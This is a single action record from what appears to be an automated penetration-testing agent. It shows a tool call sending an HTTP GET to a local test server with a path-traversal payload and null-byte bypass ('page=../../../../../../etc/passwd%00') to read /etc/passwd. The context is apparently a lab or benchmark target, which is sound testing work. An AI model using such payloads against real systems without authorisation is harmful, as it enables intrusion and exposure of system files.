# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试空字节截断载荷完成剩余覆盖

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含root:或Directory traversal detected","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"https\": \"auto\", \"keyword\": \"root:\", \"method\": \"GET\", \"query-params\": \"page=../../../../../../etc/passwd%00\", \"redirect-times\": 3, \"show-request\": \"yes\", \"timeout\": 10, \"url\": \"http://127.0.0.1:32794/index.php\"}","human_readable_thought":"测试空字节截断载荷完成剩余覆盖","identifier":"page_null_byte_bypass","next_movements":[{"id":"page_bypass_remaining","op":"doing"}]}
```

